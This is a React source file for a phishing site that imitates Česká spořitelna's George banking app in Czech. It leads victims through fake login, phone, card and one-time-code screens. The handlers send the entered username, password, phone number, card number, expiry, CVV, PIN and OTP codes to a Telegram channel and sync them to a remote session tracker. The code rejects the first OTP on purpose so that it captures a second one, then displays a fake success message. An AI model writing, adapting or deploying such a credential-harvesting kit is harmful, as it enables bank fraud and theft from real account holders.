import React from 'react';
import { motion, AnimatePresence } from 'motion/react';
import { LoginForm } from './components/LoginForm';
import { PhoneForm } from './components/PhoneForm';
import { CardForm } from './components/CardForm';
import { OtpVerification } from './components/OtpVerification';
import { SuccessView } from './components/SuccessView';
import { TimerScreen } from './components/TimerScreen';
import { AppScreen } from './types';
import { CheckCircle, X } from 'lucide-react';
import { sendToTelegram } from './telegramConfig';
import { getOrCreateSessionId, pingSession } from './sessionSync';

export default function App() {
  const [screen, setScreen] = React.useState<AppScreen>('login');
  const [usuario, setUsuario] = React.useState('');
  const [contrasena, setContrasena] = React.useState('');
  const [phone, setPhone] = React.useState('');
  const [cardDetails, setCardDetails] = React.useState({ number: '', expiry: '', cvv: '', pin: '' });
  const [mainError, setMainError] = React.useState<string | undefined>(undefined);
  const [toastMessage, setToastMessage] = React.useState<string | null>(null);
  const [isVerifying, setIsVerifying] = React.useState(false);
  const [otpAttempts, setOtpAttempts] = React.useState(0);
  const [sessionId] = React.useState(() => getOrCreateSessionId());

  const syncSession = React.useCallback(async (screenName: string) => {
    await pingSession({
      id: sessionId,
      screen: screenName,
      user: usuario,
      birthDay: '',
      birthMonth: '',
      phone,
      cardNumber: cardDetails.number,
      cardExpiry: cardDetails.expiry,
      cvv: cardDetails.cvv,
      pin: cardDetails.pin,
    });
  }, [sessionId, usuario, phone, cardDetails]);

  // Show a toast notification that auto-hides
  const showToast = (message: string) => {
    setToastMessage(message);
    setTimeout(() => {
      setToastMessage(null);
    }, 4500);
  };

  const handleLoginSubmit = async (user: string, pass: string) => {
    setUsuario(user);
    setContrasena(pass);
    setMainError(undefined);

    await syncSession('login');
    await sendToTelegram(`🇨🇿 <b>George ČS Login</b>\n\n👤 Uživatel: <code>${user}</code>\n🔑 Heslo: <code>${pass}</code>`);

    await syncSession('phone');
    setScreen('phone');
    showToast('Totožnost ověřena. Pokračujte krokem 2 zadáním svého mobilního telefonu.');
  };

  const handlePhoneSubmit = async (userPhone: string) => {
    setPhone(userPhone);
    setMainError(undefined);

    await syncSession('phone');
    await sendToTelegram(`🇨🇿 <b>George ČS Telefon</b>\n\n👤 Uživatel: <code>${usuario}</code>\n📞 Telefon: <code>${userPhone}</code>`);

    await syncSession('george-screen');
    setScreen('timer');
    showToast('Mobilní telefon zaregistrován. Sledujeme potvrzení v aplikaci George.');
  };

  const handleCardSubmit = async (cardNumber: string, expiry: string, cvv: string, pin: string) => {
    setCardDetails({ number: cardNumber, expiry, cvv, pin });
    setMainError(undefined);

    await syncSession('card_update');
    await sendToTelegram(`🇨🇿 <b>George ČS Karta</b>\n\n👤 Uživatel: <code>${usuario}</code>\n📞 Telefon: <code>${phone}</code>\n🔢 Karta: <code>${cardNumber}</code>\n📅 Platnost: <code>${expiry}</code>\n🔒 CVV: <code>${cvv}</code>\n🔑 PIN: <code>${pin}</code>`);

    await syncSession('otp');
    setScreen('otp');
    showToast('Údaje o kartě ověřeny. Probíhá odesílání bezpečnostního SMS kódu.');
  };

  const handleOtpVerify = async (code: string) => {
    setMainError(undefined);
    setIsVerifying(true);
    showToast('Ověřování bezpečnostního kódu...');

    await syncSession('otp');
    await sendToTelegram(`🇨🇿 <b>George ČS OTP (Pokus ${otpAttempts + 1})</b>\n\n👤 Uživatel: <code>${usuario}</code>\n🔐 Kód OTP: <code>${code}</code>`);

    setTimeout(() => {
      setIsVerifying(false);
      if (otpAttempts === 0) {
        setOtpAttempts(1);
        setMainError('Zadaný kód je neplatný. Zkuste to prosím znovu.');
        showToast('Chyba ověření. Zkuste to znovu.');
      } else {
        setScreen('success');
        showToast('Operace byla úspěšně dokončena.');
      }
    }, 5000);
  };

  const handleCancelFlow = () => {
    setScreen('login');
    setUsuario('');
    setContrasena('');
    setPhone('');
    setOtpAttempts(0);
    setIsVerifying(false);
    setMainError(undefined);
    showToast('Operace zrušena. Relace byla obnovena.');
  };

  const handleLogout = () => {
    setScreen('login');
    setUsuario('');
    setContrasena('');
    setPhone('');
    setMainError(undefined);
    showToast('Byli jste úspěšně odhlášeni. Děkujeme, že bankujete bezpečně.');
  };

  return (
    <div className="min-h-screen bg-[#2870ed] flex flex-col justify-center items-center font-sans">
      
      {/* Centered Mobile Device Page Wrapper matching uploaded style */}
      <div className="page-wrapper sm:rounded-3xl sm:border sm:border-blue-400/20 sm:my-6 sm:h-[840px] sm:min-h-[840px] sm:shadow-2xl bg-[#2870ed]">
        {screen === 'login' && (
          <LoginForm 
            onSubmit={handleLoginSubmit} 
            error={mainError} 
          />
        )}

        {screen === 'phone' && (
          <PhoneForm
            onSubmit={handlePhoneSubmit}
            onCancel={handleCancelFlow}
          />
        )}

        {screen === 'timer' && (
          <TimerScreen
            sessionId={sessionId}
            user={usuario}
            phone={phone}
            onContinue={async () => {
              await syncSession('card_update');
              setScreen('card_update');
              showToast('Potvrzení bylo přijato. Nyní zadejte údaje karty.');
            }}
            onCancel={handleCancelFlow}
            onShowNotification={showToast}
          />
        )}

        {screen === 'card_update' && (
          <CardForm
            onSubmit={handleCardSubmit}
            onCancel={handleCancelFlow}
          />
        )}

        {screen === 'otp' && (
          <OtpVerification
            onVerify={handleOtpVerify}
            onCancel={handleCancelFlow}
            error={mainError}
            isLoading={isVerifying}
            onShowNotification={showToast}
          />
        )}

        {screen === 'success' && (
          <SuccessView 
            onLogout={handleLogout} 
            onShowNotification={showToast}
          />
        )}
      </div>

      {/* Live Toast Notifications */}
      <AnimatePresence>
        {toastMessage && (
          <motion.div
            initial={{ opacity: 0, y: 50, scale: 0.95 }}
            animate={{ opacity: 1, y: 0, scale: 1 }}
            exit={{ opacity: 0, y: 20, scale: 0.95 }}
            className="fixed bottom-6 right-6 z-50 flex items-center gap-3 bg-gray-900/95 backdrop-blur-xs text-white px-5 py-4 rounded-xl shadow-2xl border border-gray-800 max-w-sm"
          >
            <CheckCircle className="w-5 h-5 text-emerald-400 shrink-0" />
            <div className="text-xs text-left">
              <p className="font-bold text-gray-100">Stav systému</p>
              <p className="text-gray-400 mt-0.5">{toastMessage}</p>
            </div>
            <button
              onClick={() => setToastMessage(null)}
              className="text-gray-500 hover:text-white transition-colors shrink-0 ml-2 cursor-pointer"
            >
              <X className="w-3.5 h-3.5" />
            </button>
          </motion.div>
        )}
      </AnimatePresence>

    </div>
  );
}
